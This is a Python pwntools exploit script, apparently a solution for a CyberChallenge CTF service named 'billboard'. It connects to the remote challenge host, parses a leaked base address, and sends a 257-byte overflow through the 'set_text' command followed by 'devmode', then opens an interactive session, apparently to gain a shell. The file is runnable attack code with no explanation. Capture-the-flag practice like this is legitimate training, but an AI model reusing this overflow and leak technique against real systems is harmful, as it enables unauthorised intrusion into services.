#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template server
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'server')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Partial RELRO
# Stack:      Canary found
# NX:         NX enabled
# PIE:        No PIE (0x400000)
# Stripped:   No


shell_offset = 0x00000000000008a4


io = remote("billboard.challs.cyberchallenge.it", 9120)

io.sendline(b"modinfo")

print("[SERVER] " + io.recvuntil(b"Base address: ").decode())

base_addr = int(io.recvuntil(b"\n", drop=True),16)

shell_addr = base_addr + shell_offset


print(hex(base_addr))

print(hex(shell_addr))

payload = flat(
    b"set_text " + b"a"*256 + b"1",
)

print(io.sendlineafter(b'> ',payload).decode())

print(io.sendlineafter(b'> ',b'devmode').decode())




io.interactive()

